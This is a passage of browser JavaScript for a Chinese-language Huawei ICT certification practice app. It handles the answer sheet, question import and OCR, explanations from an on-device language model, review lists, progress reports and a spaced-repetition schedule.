        if (mark.textContent !== want) mark.textContent = want;
        SHEET_CELLS[i].title = "做过 " + t.n + " 次，对 " + t.ok + " 次";
      } else if (mark) {
        mark.parentNode.removeChild(mark);
      }
    }
    if (SHEET_CELLS.length < S.items.length) sheetFillRest(sheet, key);
    keepSheetCur(sheet);
  }

  // 当前题在答题卡里自动滚进视野，别让人去几百格里翻
  function keepSheetCur(sheet) {
    var cur = sheet.querySelector(".cell.cur");
    if (!cur) return;
    var top = cur.offsetTop, h = cur.offsetHeight, st = sheet.scrollTop, vh = sheet.clientHeight;
    if (top < st) sheet.scrollTop = Math.max(0, top - 4);
    else if (top + h > st + vh) sheet.scrollTop = top - vh + h + 4;
  }

  function bindSheetTools() {
    var inp = document.getElementById("jumpNo"), btn = document.getElementById("sheetToggle");
    var qs = document.querySelector(".qside");
    if (inp) {
      inp.addEventListener("keydown", function (ev) {
        if (ev.key !== "Enter") return;
        var n = parseInt(inp.value, 10);
        if (!n || !S.items.length) return;
        n = Math.min(Math.max(n, 1), S.items.length) - 1;
        S.i = n; S.ghosted = false; S.selfJudge = null;
        inp.value = ""; inp.blur();
        renderQ(); renderSheet(); renderProgress();
      });
    }
    if (btn && qs) {
      btn.addEventListener("click", function () {
        var mini = qs.classList.toggle("mini");
        btn.textContent = mini ? "展开" : "收起";
        if (!mini) keepSheetCur(document.getElementById("sheet"));
      });
    }
  }

  function renderProgress() {
    var done = S.items.filter(function (q) { return store.ans[q.id]; }).length;
    var okN = S.items.filter(function (q) { var r = store.ans[q.id]; return r && r.ok; }).length;
    document.getElementById("stageProg").textContent = (S.i + 1) + " / " + S.items.length + " · 已答 " + done + " · 对 " + okN;
    document.getElementById("sheetStat").textContent = done + "/" + S.items.length;
    /* 顶栏那组小数字：只摆「对 / 错 / 正确率」，扫一眼就知道这轮什么水平 */
    var bad = done - okN, pct = done ? Math.round(okN / done * 100) : null;
    var eOk = document.getElementById("dOk"), eBad = document.getElementById("dBad"), eRate = document.getElementById("dRate");
    if (eOk) eOk.textContent = okN;
    if (eBad) eBad.textContent = bad;
    if (eRate) {
      eRate.textContent = pct === null ? "—" : pct + "%";
      eRate.className = pct === null ? "" : (pct >= 90 ? "great" : (pct >= 70 ? "mid" : "bad"));
    }
    var strip = document.getElementById("dashStrip");
    if (strip) strip.hidden = !S.items.length;
    renderSegBar();
  }

  function flashNav(msg) {
    var tip = document.getElementById("navTip");
    if (!tip) return;
    tip.textContent = msg;
    setTimeout(function () { tip.textContent = ""; }, 2200);
  }

  function go(d) {
    if (!S.items.length) return;
    S.i = (S.i + d + S.items.length) % S.items.length;
    S.ghosted = false; S.selfJudge = null;
    renderQ(); renderSheet(); renderProgress();
  }
  /* ---------- 本机模型 ---------- */
  function lmApi() {
    return window.LanguageModel || (window.ai && window.ai.languageModel) || null;
  }
  function lmState() {
    var api = lmApi();
    if (!api) return Promise.resolve("absent");
    if (typeof api.availability === "function") {
      try { return Promise.resolve(api.availability()).catch(function () { return "unknown"; }); }
      catch (e) { return Promise.resolve("unknown"); }
    }
    return Promise.resolve("unknown");
  }
  function setAiBadge(state) {
    var dot = document.getElementById("aiDot"), tx = document.getElementById("aiText");
    if (!dot || !tx) return;
    var map = {
      available: ["on", "本机模型可用"],
      readily: ["on", "本机模型可用"],
      downloadable: ["warn", "本机模型待下载"],
      downloading: ["warn", "本机模型下载中"],
      after_download: ["warn", "本机模型待下载"],
      unavailable: ["off", "本机模型不可用"],
      absent: ["off", "无本机模型"],
      unknown: ["warn", "本机模型未就绪"]
    };
    var item = map[state] || map.unknown;
    dot.className = "ai-dot " + item[0];
    tx.textContent = item[1];
    var st = document.getElementById("stLM");
    if (st) st.textContent = item[1];
  }

  function parseLoose(out) {
    var s = String(out || "");
    var a = s.indexOf("{"), b = s.lastIndexOf("}");
    if (a > -1 && b > a) {
      try { return JSON.parse(s.slice(a, b + 1)); } catch (e) {}
    }
    return { why: s.slice(0, 120), trap: "", anchor: "" };
  }

  function aiExplain(q, btn) {
    var api = lmApi();
    if (!api) return;
    btn.disabled = true;
    var back = btn.textContent;
    btn.textContent = "生成中…";
    var opts = q.o.map(function (t, i) { return LETTERS[i] + ". " + t; }).join("\n");
    var prompt = "你是华为 ICT 认证备考助教。只输出严格 JSON，不要解释与代码块：\n" +
      "{\"why\":\"答案为什么是它，40 字内\",\"trap\":\"最可能的错因，30 字内\",\"anchor\":\"一句视觉联想，把考点词与答案绑成画面，30 字内\"}\n\n" +
      "题型：" + (TYPE[q.t] || "单选") + "\n题干：" + q.q + "\n选项：\n" + opts +
      "\n正确答案：" + (isFill(q) ? (q.af || "原卷没写") : fmtAns(q));
    var create = function () {
      return api.create ? api.create({ temperature: 0.2 }) : api.createSession();
    };
    Promise.resolve(create()).then(function (sess) {
      return sess.prompt(prompt).then(function (out) {
        if (sess.destroy) { try { sess.destroy(); } catch (e) {} }
        return out;
      });
    }).then(function (out) {
      var o = parseLoose(out);
      store.cache[q.id] = {
        why: String(o.why || "").slice(0, 160),
        trap: String(o.trap || "").slice(0, 160),
        anchor: String(o.anchor || "").slice(0, 160)
      };
      persist();
      renderQ();
    }).catch(function () {
      btn.disabled = false;
      btn.textContent = "生成失败，点此重试";
      setTimeout(function () { btn.textContent = back; }, 2400);
    });
  }

  /* ---------- 导入解析 ---------- */
  var parsed = [];
  var parsedName = "";

  function msg(t) {
    var el = document.getElementById("parseMsg");
    if (el) el.textContent = t;
  }

  function splitCsvLine(line) {
    var out = [], cur = "", q = false;
    for (var i = 0; i < line.length; i++) {
      var c = line[i];
      if (c === '"') { q = !q; continue; }
      if (c === "," && !q) { out.push(cur); cur = ""; continue; }
      cur += c;
    }
    out.push(cur);
    return out.map(function (s) { return s.trim(); });
  }

  function normalizeType(q) {
    if (q.t) return q.t;
    if (q.o && q.o.length === 2 && /正确|对/.test(q.o[0]) && /错误|错/.test(q.o[1])) return "j";
    if ((q.a || []).length > 1) return "m";
    return "s";
  }

  function parseCsv(text) {
    var lines = text.split(/\r?\n/).filter(function (l) { return l.trim(); });
    if (lines.length < 2) return [];
    var head = splitCsvLine(lines[0]);
    var iQ = head.findIndex(function (h) { return /题干|题目|question/i.test(h); });
    var iO = head.findIndex(function (h) { return /选项|options/i.test(h); });
    var iA = head.findIndex(function (h) { return /答案|answer/i.test(h); });
    var iE = head.findIndex(function (h) { return /解析|explain|analysis/i.test(h); });
    if (iQ < 0 || iA < 0) return [];
    return lines.slice(1).map(function (line, k) {
      var c = splitCsvLine(line);
      var raw = (iO > -1 ? c[iO] : "") || "";
      var opts = raw.split(/[|｜]/).map(function (s) { return s.replace(/^\s*[A-F][\.、)．]\s*/, "").trim(); }).filter(Boolean);
      var ans = ((c[iA] || "").match(/[A-F]/g) || []);
      return {
        id: 900000 + k,
        b: "local",
        bn: parsedName || "本地导入",
        no: k + 1,
        t: opts.length === 2 && /正确|对/.test(opts[0]) ? "j" : (ans.length > 1 ? "m" : "s"),
        q: c[iQ] || "",
        o: opts,
        a: ans,
        topic: "本地导入",
        tier: "g",
        explain: iE > -1 ? c[iE] : ""
      };
    }).filter(function (x) { return x.q && x.o.length; });
  }

  function parsePlain(text) {
    var blocks = text.split(/\n(?=\s*(?:(?:第\s*)?\d{1,3}\s*[\.、)）]|第\s*\d{1,3}\s*题))/);
    var out = [];
    blocks.forEach(function (blk, k) {
      var lines = blk.split(/\r?\n/).map(function (l) { return l.trim(); }).filter(Boolean);
      if (!lines.length) return;
      var stem = lines[0].replace(/^\s*(?:第\s*)?\d{1,3}\s*[\.、)）]\s*/, "").replace(/^第\s*\d{1,3}\s*题\s*/, "");
      var opts = [], ans = [], expl = "";
      lines.slice(1).forEach(function (l) {
        var m = l.match(/^([A-F])\s*[\.、)．:：]\s*(.+)$/);
        if (m) { opts.push(m[2].trim()); return; }
        var am = l.match(/^(?:正确答案|答案|answer)\s*[:：]?\s*([A-F][A-F、,，\s]*)$/i);
        if (am) { ans = (am[1].match(/[A-F]/g) || []); return; }
        var em = l.match(/^(?:解析|错因|explain)\s*[:：]\s*(.+)$/i);
        if (em) expl = em[1].trim();
      });
      if (!stem || !opts.length) return;
      out.push({
        id: 900000 + k,
        b: "local",
        bn: parsedName || "本地导入",
        no: k + 1,
        t: opts.length === 2 && /正确|对/.test(opts[0]) ? "j" : (ans.length > 1 ? "m" : "s"),
        q: stem,
        o: opts,
        a: ans,
        topic: "本地导入",
        tier: "g",
        explain: expl
      });
    });
    return out.filter(function (x) { return x.q; });
  }

  function parseAny(text) {
    var t = text.trim();
    if (!t) return [];
    if (t[0] === "[" || t[0] === "{") {
      try {
        var j = JSON.parse(t);
        var arr = Array.isArray(j) ? j : (j.questions || []);
        return arr.map(function (x, k) {
          var opts = x.o || x.options || [];
          return {
            id: 900000 + k, b: "local", bn: parsedName || "本地导入", no: k + 1,
            t: normalizeType({ t: x.t, o: opts, a: x.a || x.answer || [] }),
            q: x.q || x.question || x.stem || "",
            o: opts.map(function (s) { return String(s).replace(/^\s*[A-F][\.、)．]\s*/, ""); }),
            a: String(x.a || x.answer || "").match(/[A-F]/g) || [],
            topic: "本地导入", tier: "g", explain: x.explain || ""
          };
        }).filter(function (x) { return x.q && x.o.length; });
      } catch (e) { return []; }
    }
    var csv = parseCsv(t);
    if (csv.length) return csv;
    return parsePlain(t);
  }

  function renderPreview() {
    var wrap = document.getElementById("pvWrap");
    if (!wrap) return;
    if (!parsed.length) { wrap.innerHTML = '<div class="empty">没有解析出题目，换个格式再试</div>'; return; }
    wrap.innerHTML = '<table><thead><tr><th>#</th><th>题干</th><th>答案</th><th>题型</th></tr></thead><tbody>' +
      parsed.slice(0, 8).map(function (q, i) {
        return '<tr><td class="mono">' + (i + 1) + '</td><td class="cut">' + esc(q.q) + '</td><td class="mono">' +
          (q.a.join("、") || "—") + '</td><td>' + (TYPE[q.t] || "单选") + '</td></tr>';
      }).join("") + '</tbody></table>' +
      (parsed.length > 8 ? '<div class="empty">共 ' + parsed.length + ' 题，前 8 题预览</div>' : "");
    document.getElementById("saveBankBtn").disabled = false;
  }

  function readFile(file) {
    parsedName = file.name.replace(/\.[^.]+$/, "");
    if (/^image\//.test(file.type)) { ocrImage(file); return; }
    var fr = new FileReader();
    fr.onload = function () {
      document.getElementById("rawText").value = String(fr.result || "").slice(0, 200000);
      msg("已读取 " + file.name + "，点解析");
    };
    fr.readAsText(file, "utf-8");
  }

  function ocrImage(file) {
    if (!("TextDetector" in window)) {
      msg("本机浏览器没有本地 OCR，请把图片里的文字复制出来粘贴到左侧");
      return;
    }
    msg("本机 OCR 识别中…");
    createImageBitmap(file).then(function (bmp) {
      var d = new window.TextDetector();
      return d.detect(bmp).then(function (blocks) {
        var text = blocks.map(function (b) { return b.rawValue; }).join("\n");
        document.getElementById("rawText").value = text;
        msg("OCR 完成，识别 " + blocks.length + " 段文字，点解析");
      });
    }).catch(function () { msg("OCR 失败，请改用粘贴文字"); });
  }

  /* ---------- 复习单与总体总结 ---------- */
  var RV = { scope: "all", items: [], title: "", bound: false };
  var RP_TEXT = "";

  function allItems() {
    var a = Q.slice();
    store.custom.forEach(function (cb) { a = a.concat(cb.questions); });
    return a;
  }
  function openOverlay(id) {
    var el = document.getElementById(id);
    if (!el) return;
    el.hidden = false;
    document.body.style.overflow = "hidden";
  }
  function closeOverlay(id) {
    var el = document.getElementById(id);
    if (!el) return;
    el.hidden = true;
    if (document.getElementById("stage").hidden) document.body.style.overflow = "";
  }
  function scopeItems(items, scope) {
    return items.filter(function (q) {
      var rec = store.ans[q.id];
      if (scope === "all") return true;
      if (scope === "wrong") return !!store.ans[q.id] && isWrongNow(q);
      if (scope === "right") return isMastered(q);
      if (scope === "undo") return !rec;
      if (scope === "mark") return store.mark.indexOf(q.id) > -1;
      return true;
    });
  }

  function openReview(items, title) {
    RV.items = items.slice();
    RV.title = title || "当前题库";
    var hasWrong = items.some(function (q) { return !!store.ans[q.id] && isWrongNow(q); });
    RV.scope = hasWrong ? "wrong" : "all";
    if (!RV.bound) {
      RV.bound = true;
      Array.prototype.forEach.call(document.querySelectorAll("#reviewOv .rv-chips .chip"), function (c) {
        c.addEventListener("click", function () {
          RV.scope = c.getAttribute("data-scope");
          renderReview();
        });
      });
    }
    renderReview();
    openOverlay("reviewOv");
  }

  function renderReview() {
    var list = scopeItems(RV.items, RV.scope);
    Array.prototype.forEach.call(document.querySelectorAll("#reviewOv .rv-chips .chip"), function (x) {
      x.classList.toggle("on", x.getAttribute("data-scope") === RV.scope);
    });
    document.getElementById("rvTitle").textContent = "复习单 · " + RV.title;
    document.getElementById("rvMeta").textContent = list.length + " 题 · " +
      new Date().toLocaleString("zh-CN", { month: "2-digit", day: "2-digit", hour: "2-digit", minute: "2-digit" }) +
      " · 点行末「去做」回到原题作答";
    document.getElementById("rvQuick").innerHTML = list.length
      ? list.map(function (q) {
        return '<span><em>' + (q.no || "?") + '</em><b>' + ((q.a || []).join("、") || "—") + '</b></span>';
      }).join("")
      : '<span class="cap">这个筛选下没有题</span>';

    var groups = {};
    list.forEach(function (q) {
      var k = q.tier || "g";
      (groups[k] = groups[k] || []).push(q);
    });
    var html = ["g", "y", "r", ""].map(function (k) {
      var g = groups[k];
      if (!g || !g.length) return "";
      var tt = TIER[k] || { t: "未分档", d: "" };
      return '<div class="rv-grp"><div class="rv-gh"><i class="dot ' + tt.d + '"></i>' + tt.t + ' · ' + g.length + ' 题</div>' +
        '<table class="mini"><tbody>' + g.map(function (q) {
          var rec = store.ans[q.id];
          var st = !rec ? "未做" : (inReview(q) ? "复测中" : (rec.ok ? "绿勾" : "红叉"));
          var stc = st === "绿勾" ? "#0B4A3A" : (st === "未做" ? "#8A928B" : "#8C3428");
          return '<tr>' +
            '<td class="mono" style="width:54px">' + (q.no || "—") + '</td>' +
            '<td class="mono" style="width:62px;color:#0B4A3A">' + ((q.a || []).join("、") || "—") + '</td>' +
            '<td class="cut">' + esc(q.q) + '</td>' +
            '<td style="width:46px;font-size:11.5px;color:' + stc + '">' + st + '</td>' +
            '<td style="width:46px"><button class="go rv-go" data-qid="' + q.id + '">去做</button></td></tr>';
        }).join("") + '</tbody></table></div>';
    }).join("");
    document.getElementById("rvBody").innerHTML = html || '<div class="empty">没有题目</div>';
    Array.prototype.forEach.call(document.querySelectorAll("#rvBody .rv-go"), function (b) {
      b.addEventListener("click", function () { gotoQuestion(parseInt(b.getAttribute("data-qid"), 10)); });
    });
  }

  function gotoQuestion(id) {
    closeOverlay("reviewOv"); closeOverlay("reportOv"); closeOverlay("searchOv");
    var q = null;
    var all = allItems();
    for (var i = 0; i < all.length; i++) if (all[i].id === id) { q = all[i]; break; }
    if (!q) return;
    var ck = null;
    Object.keys(CASES).forEach(function (k) {
      if (CASES[k].banks.indexOf(q.b) > -1) ck = k;
    });
    if (ck) {
      openCase(ck);
      if (q.b && CASES[ck].banks.length > 1) switchSub(q.b);
    } else if (document.getElementById("stage").hidden) {
      openDrill("all", "seq");
    }
    var idx = -1;
    for (var j = 0; j < S.items.length; j++) if (S.items[j].id === id) { idx = j; break; }
    if (idx > -1) {
      S.i = idx; S.ghosted = false; S.recite = false; S.qa = false;
      renderQ(); renderSheet(); renderProgress();
    }
  }

  function statsOf(items) {
    var done = 0, right = 0, wrong = 0, undo = 0, repair = 0;
    var topic = {}, type = {}, tierW = { g: 0, y: 0, r: 0 };
    items.forEach(function (q) {
      var rec = store.ans[q.id];
      if (!rec) { undo++; return; }
      done++;
      var t = q.topic || "未归类";
      topic[t] = topic[t] || { n: 0, w: 0 };
      topic[t].n++;
      type[q.t] = type[q.t] || { n: 0, w: 0 };
      type[q.t].n++;
      if (rec.ok) { right++; if (store.wrongAt[q.id]) repair++; }
      else {
        wrong++; topic[t].w++; type[q.t].w++;
        tierW[q.tier || "g"] = (tierW[q.tier || "g"] || 0) + 1;
      }
    });
    return {
      total: items.length, done: done, right: right, wrong: wrong, undo: undo, repair: repair,
      acc: done ? Math.round(right / done * 100) : 0, topic: topic, type: type, tierW: tierW
    };
  }

  function renderReport(items, title) {
    var st = statsOf(items);
    var pl = planOf(items);
    document.getElementById("rpTitle").textContent = "总体总结 · " + title;
    var kv = [["题量", st.total], ["已答", st.done], ["未做", st.undo], ["答对", st.right], ["答错", st.wrong],
      ["正确率", st.acc + "%"], ["待复测", pl.review.length], ["到期", pl.due.length]];
    document.getElementById("rpKv").innerHTML = kv.map(function (x) {
      return '<div><div class="v">' + x[1] + '</div><div class="t">' + x[0] + '</div></div>';
    }).join("");

    var tp = Object.keys(st.topic).map(function (k) {
      var o = st.topic[k];
      return { k: k, n: o.n, w: o.w, r: o.n ? Math.round(o.w / o.n * 100) : 0 };
    }).filter(function (x) { return x.n > 0; })
      .sort(function (a, b) { return b.w - a.w || b.r - a.r; })
      .slice(0, 6);
    var maxW = tp.length ? Math.max.apply(null, tp.map(function (x) { return x.w; })) || 1 : 1;
    document.getElementById("rpTopic").innerHTML = tp.length ? tp.map(function (x) {
      return '<div class="bar-row"><span class="cut">' + esc(x.k) + '</span>' +
        '<span class="bar-track"><i class="bar-fill" style="width:' + Math.round(x.w / maxW * 100) + '%"></i></span>' +
        '<span class="mono">' + x.w + '/' + x.n + '</span></div>';
    }).join("") : '<div class="empty">还没有作答记录</div>';

    var types = [["s", "单选"], ["m", "多选"], ["j", "判断"]];
    document.getElementById("rpType").innerHTML = types.map(function (t) {
      var o = st.type[t[0]];
      if (!o || !o.n) return "";
      var acc = Math.round((o.n - o.w) / o.n * 100);
      return '<div class="bar-row"><span>' + t[1] + '</span>' +
        '<span class="bar-track"><i class="bar-fill" style="width:' + acc + '%"></i></span>' +
        '<span class="mono">' + acc + '%</span></div>';
    }).join("") || '<div class="empty">还没有作答记录</div>';

    document.getElementById("rpTier").innerHTML =
      '<div class="rv-gh"><i class="dot g"></i>综合常规 ' + (st.tierW.g || 0) + ' 道错</div>' +
      '<div class="rv-gh"><i class="dot y"></i>细节易错 ' + (st.tierW.y || 0) + ' 道错</div>' +
      '<div class="rv-gh"><i class="dot r"></i>低频可跳 ' + (st.tierW.r || 0) + ' 道错</div>';

    var steps = [];
    if (pl.due.length) steps.push("有 " + pl.due.length + " 道到期复测，先清到期，再补新题。");
    if (st.done === 0) steps.push("这个范围还没开始答，先做 10 题再回来总结。");
    if (st.wrong) steps.push("红叉存量 " + st.wrong + " 题：先只开红叉区，逐字看解析，别回头刷绿勾。");
    if (st.repair) steps.push("已修复 " + st.repair + " 题：这些题曾经错过，第 3 天遮住答案口头复述，确认不是假性记忆。");
    if (st.undo) steps.push("还剩 " + st.undo + " 题没做：先做完再谈总结，蒙对的不算绿勾。");
    if (tp.length && tp[0].w) steps.push("错得最多的是「" + tp[0].k + "」：把这一组的题连成一条线，做一道会一类。");
    if (!steps.length) steps.push("这一轮没有错题，按第 7 天节奏回原题库抽 10 题复测即可。");
    document.getElementById("rpNext").innerHTML = steps.map(function (s) { return "<li>" + esc(s) + "</li>"; }).join("");

    var top3 = tp.slice(0, 3).map(function (x) { return x.k + "（错 " + x.w + "/" + x.n + "）"; }).join("、");
    RP_TEXT = "【总体总结 · " + title + "】\n" +
      "题量 " + st.total + " · 已答 " + st.done + " · 未做 " + st.undo + " · 答对 " + st.right +
      " · 答错 " + st.wrong + " · 正确率 " + st.acc + "%\n" +
      (top3 ? "错处集中：" + top3 + "\n" : "") +
      "下一步：" + steps.join("；") + "\n";
  }

  function openReport(items, title) {
    renderReport(items, title);
    openOverlay("reportOv");
  }

  function schedLine(q) {
    var sc = store.sched[q.id];
    var rec = store.ans[q.id];
    if (!sc) return "";
    var days = function (t) { return Math.max(1, Math.ceil((t - Date.now()) / DAY)); };
    if (sc.s === 1 && rec && !rec.ok) return "已进红叉：第 1 天看解析，第 3 天遮答案口头复述（约 " + days(sc.next) + " 天后）";
    if (sc.s === 1) return "复测没通过，回到第 1 天：先看解析，再等第 3 天复述";
    if (sc.s === 2) return "第 3 天复述通过 · 第 7 天回原题库重做（约 " + days(sc.next) + " 天后）";
    if (sc.s === 4) return "第 7 天重做通过：出库，进绿勾，不再排期";
    return "首次答对，不进红叉；绿勾只扫答案，确认不是蒙对的";
  }

  /* ---------- 今日任务 ---------- */
  function inReview(q) {
    var sc = store.sched[q.id];
    return !!(sc && sc.s > 0 && sc.s < 4);
  }
  function isWrongNow(q) {
    if (inReview(q)) return true;
    var rec = store.ans[q.id];
    return !!rec && !rec.ok;
  }
  function isMastered(q) {
    var rec = store.ans[q.id];
    return !!rec && rec.ok && !inReview(q);
  }

  function planOf(items) {
    var now = Date.now();
    var due = [], review = [], fresh = [], mastered = [];
    items.forEach(function (q) {
      var sc = store.sched[q.id];
      var rec = store.ans[q.id];
      if (sc && sc.s > 0 && sc.s < 4) {
        review.push(q);
        if (sc.next <= now) due.push(q);
        return;
      }
      if (!rec) { fresh.push(q); return; }
      if (isMastered(q)) mastered.push(q);
    });
    return { due: due, review: review, fresh: fresh, mastered: mastered };
  }

  function tierRank(q) {
    return q.tier === "g" ? 0 : q.tier === "y" ? 1 : 2;
  }

  function todayItems() {
    var all = allItems();
    var p = planOf(all);
    var items = p.due.slice();
    var fresh = p.fresh.slice().sort(function (a, b) { return tierRank(a) - tierRank(b); });
    items = items.concat(fresh.slice(0, 20));
    if (!items.length) items = all.slice(0, 30);
    return { items: items, due: p.due.length, fresh: p.fresh.length };
  }

  function renderPlan() {
    var all = allItems();
    var p = planOf(all);
    var pct = all.length ? p.mastered.length / all.length * 100 : 0;
    var mast = pct >= 10 ? String(Math.round(pct)) : (pct > 0 ? pct.toFixed(1) : "0");
    var d = document.getElementById("pDue");
    if (d) d.textContent = p.due.length;
    var nEl = document.getElementById("pNew");
    if (nEl) nEl.textContent = p.fresh.length;
    var rEl = document.getElementById("pReview");
    if (rEl) rEl.textContent = p.review.length;
    var mEl = document.getElementById("pMast");
    if (mEl) mEl.innerHTML = mast + "<small>%</small>";
    var note = document.getElementById("pNote");
    if (note) {
      note.textContent = p.due.length
        ? "先清 " + p.due.length + " 道到期题，再补新题，错题按 3 / 7 天回流"
        : "没有到期题；从新题和薄弱知识点接着做";
    }
  }

  function openToday() {
    var t = todayItems();
    openDrill("all", "due", t.items, "今日任务 · 到期 " + t.due + " / 新题 " + Math.min(20, t.fresh));
    markModes();
  }

  /* ---------- 整卷：答题卡 / 卷面 / 阅卷 ---------- */
  var PP = { items: [], title: "", undoOnly: false, mode: "card", filter: "all", resultView: "single", ri: 0, bound: false };

  function paperScope() {
    var bank = S.bank;
    if (bank === "all" || bank === "wrong" || bank === "due" || bank === "rand") return allItems();
    var custom = store.custom.filter(function (c) { return c.key === bank; })[0];
    if (custom) return custom.questions.slice();
    var list = Q.filter(function (q) { return q.b === bank; });
    return list.length ? list : allItems();
  }
  function paperTitle() {
    var bank = S.bank;
    if (bank === "all" || bank === "wrong" || bank === "due" || bank === "rand") return "全部题库";
    return document.getElementById("stageBank").textContent || "当前题库";
  }

  function openPaper(items, title, mode) {
    PP.items = items.slice();
    PP.title = title || "当前题库";
    PP.undoOnly = false;
    PP.mode = mode || "card";
    PP.filter = "all";
    PP.resultView = "single";
    PP.ri = 0;
    if (!PP.bound) {
      PP.bound = true;
      document.getElementById("ppBody").addEventListener("click", function (e) {
        var f = e.target.closest ? e.target.closest("[data-ppfilter]") : null;
        if (f) { PP.filter = f.getAttribute("data-ppfilter"); PP.ri = 0; renderPaper(); return; }
        var rv = e.target.closest ? e.target.closest("[data-rview]") : null;
        if (rv) { PP.resultView = rv.getAttribute("data-rview"); PP.ri = 0; renderPaper(); return; }
        var rg = e.target.closest ? e.target.closest("[data-rgo]") : null;
        if (rg) { resultGo(parseInt(rg.getAttribute("data-rgo"), 10)); return; }
        var mem = e.target.closest ? e.target.closest("[data-mem]") : null;
        if (mem) {
          var mid = parseInt(mem.getAttribute("data-mem"), 10), mi = -1;
          for (var j = 0; j < PP.items.length; j++) { if (PP.items[j].id === mid) { mi = j; break; } }
          closeOverlay("paperOv");
          if (mi > -1) openMem(PP.items, mi, PP.title);
          return;
        }
        var b = e.target.closest ? (e.target.closest("[data-go]") || e.target.closest(".pitem")) : null;
        var qid = b && b.getAttribute ? (b.getAttribute("data-go") || b.getAttribute("data-qid")) : null;
        if (!qid) return;
        var idx = -1;
        for (var i = 0; i < PP.items.length; i++) { if (PP.items[i].id === parseInt(qid, 10)) { idx = i; break; } }
        closeOverlay("paperOv");
        openDrill("all", "seq", PP.items, PP.title);
        if (idx > -1) { S.i = idx; renderQ(); renderSheet(); renderProgress(); }
      });
    }
    renderPaper();
    openOverlay("paperOv");
  }

  function ppStats() {
    var d = 0, r = 0, w = 0;
    PP.items.forEach(function (q) {
      var rec = store.ans[q.id];
      if (!rec) return;
      d++;
      if (rec.ok) r++; else w++;
    });
    return { total: PP.items.length, done: d, right: r, wrong: w, undo: PP.items.length - d, rate: d ? Math.round(r * 100 / d) : null };
  }

  function ppKvHtml(st) {
    return '<div class="pp-kv">' +
      '<div><b>' + st.total + '</b><span>全卷题量</span></div>' +
      '<div><b>' + st.done + '</b><span>已答</span></div>' +
      '<div><b>' + st.right + '</b><span>答对</span></div>' +
      '<div><b>' + st.wrong + '</b><span>答错</span></div>' +
      '<div><b>' + (st.rate === null ? "—" : st.rate + "%") + '</b><span>正确率</span></div>' +
      '</div>';
  }

  function renderPaper() {
    var st = ppStats();
    var types = { s: 0, m: 0, j: 0, f: 0 };
    PP.items.forEach(function (q) { types[q.t] = (types[q.t] || 0) + 1; });
    document.getElementById("ppTitle").textContent = "整卷 · " + PP.title;
    document.getElementById("ppMeta").textContent = "共 " + st.total + " 题 · 单选 " + types.s +
      " / 多选 " + types.m + " / 判断 " + types.j + (types.f ? " / 填空 " + types.f : "") +
      " · 已答 " + st.done + " · 答对 " + st.right;
    document.getElementById("ppHint").textContent = PP.mode === "result"
      ? "你的选择与正确答案并排；点「背这题」直接背。"
      : PP.mode === "list" ? "按卷面顺序读题，答案默认不露出；点题块或「去做」回原题。"
        : "一格一题：绿勾已对、红叉答错、白格未做；点题号直接回原题。";
    Array.prototype.forEach.call(document.querySelectorAll("#paperOv [data-pptab]"), function (b) {
      b.classList.toggle("on", b.getAttribute("data-pptab") === PP.mode);
    });
    document.getElementById("ppUndo").hidden = PP.mode !== "list";
    var body = document.getElementById("ppBody");
    if (!PP.items.length) { body.innerHTML = '<div class="pp-empty">这一卷没有题</div>'; return; }
    if (PP.mode === "result") body.innerHTML = paperResultHTML(st);
    else if (PP.mode === "list") body.innerHTML = paperListHTML();
    else body.innerHTML = paperCardHTML(st);
  }

  function paperCardHTML(st) {
    var marks = PP.items.filter(function (q) { return store.mark.indexOf(q.id) > -1; }).length;
    var cells = PP.items.map(function (q, i) {
      var rec = store.ans[q.id];
      var cls = rec ? (rec.ok ? " ok" : " no") : "";
      if (store.mark.indexOf(q.id) > -1) cls += " mk";
      var state = rec ? (rec.ok ? "答对" : "答错") : "未做";
      return '<button class="pcellx' + cls + '" data-go="' + q.id + '" title="第 ' + (q.no || i + 1) + ' 题 · ' + state + '">' + (q.no || i + 1) + '</button>';
    }).join("");
    return ppKvHtml(st) +
      '<div class="pp-legend"><span class="ok"><i></i>答对 ' + st.right + '</span>' +
      '<span class="no"><i></i>答错 ' + st.wrong + '</span>' +
      '<span class="todo"><i></i>未做 ' + st.undo + '</span>' +
      '<span class="mk"><i></i>标记 ' + marks + '</span></div>' +
      '<div class="pp-grid">' + cells + '</div>';
  }

  function paperListHTML() {
    var list = PP.undoOnly ? PP.items.filter(function (q) { return !store.ans[q.id]; }) : PP.items;
    return list.map(function (q, i) {
      var cls = isWrongNow(q) ? "no" : isMastered(q) ? "ok" : "";
      var st = isWrongNow(q) ? "红叉" : isMastered(q) ? "绿勾" : (store.ans[q.id] ? "已答" : "未做");
      var opts = isFill(q)
      ? ('<div class="ropt right"><b>答</b><span>' + esc(q.af || "原卷没写") + '</span><i>' +
         (rec ? "你写的：" + esc(rec.txt || "（空着）") : "未作答") + '</i></div>')
      : (q.o || []).map(function (t, k) {
        return "<li><b>" + LETTERS[k] + "</b>" + esc(t) + "</li>";
      }).join("");
      return '<div class="pitem" data-qid="' + q.id + '"><div class="phead">' +
        '<span class="mono">第 ' + (q.no || i + 1) + ' 题</span>' +
        '<span class="pill">' + (TYPE[q.t] || "单选") + '</span>' +
        '<span class="pstate ' + cls + '">' + st + '</span>' +
        '<button class="linkbtn" data-go="' + q.id + '" style="margin-left:auto">去做</button></div>' +
        '<div class="pstem">' + markWords(esc(q.q)) + '</div><ul class="popt">' + opts + '</ul></div>';
    }).join("") || '<div class="pp-empty">这一卷没有题</div>';
  }

  function paperResultList() {
    var filter = PP.filter;
    return PP.items.filter(function (q) {
      var rec = store.ans[q.id];
      if (filter === "undo") return !rec;
      if (filter === "right") return !!rec && rec.ok;
      if (filter === "wrong") return !!rec && !rec.ok;
      return true;
    });
  }

  function resultGo(d) {
    var n = paperResultList().length;
    if (!n) return;
    PP.ri = (PP.ri + d + n) % n;
    renderPaper();
  }

  function paperResultRow(q) {
    var rec = store.ans[q.id];
    var picks = rec ? rec.p.slice().sort() : [];
    var right = (q.a || []).slice().sort();
    var state = !rec ? "未作答" : (rec.ok ? "答对" : "答错");
    var cls = !rec ? "todo" : (rec.ok ? "ok" : "no");
    var opts = isFill(q)
      ? ('<div class="ropt right"><b>答</b><span>' + esc(q.af || "原卷没写") + '</span><i>' +
         (rec ? "你写的：" + esc(rec.txt || "（空着）") : "未作答") + '</i></div>')
      : (q.o || []).map(function (t, k) {
      var L = LETTERS[k];
      var isRight = right.indexOf(L) > -1;
      var isSel = picks.indexOf(L) > -1;
      var c = "ropt" + (isRight ? " right" : "") + (isSel && !isRight ? " wrong" : "");
      var tag = isRight ? (isSel ? "正确 · 你选" : "正确") : (isSel ? "你选" : "");
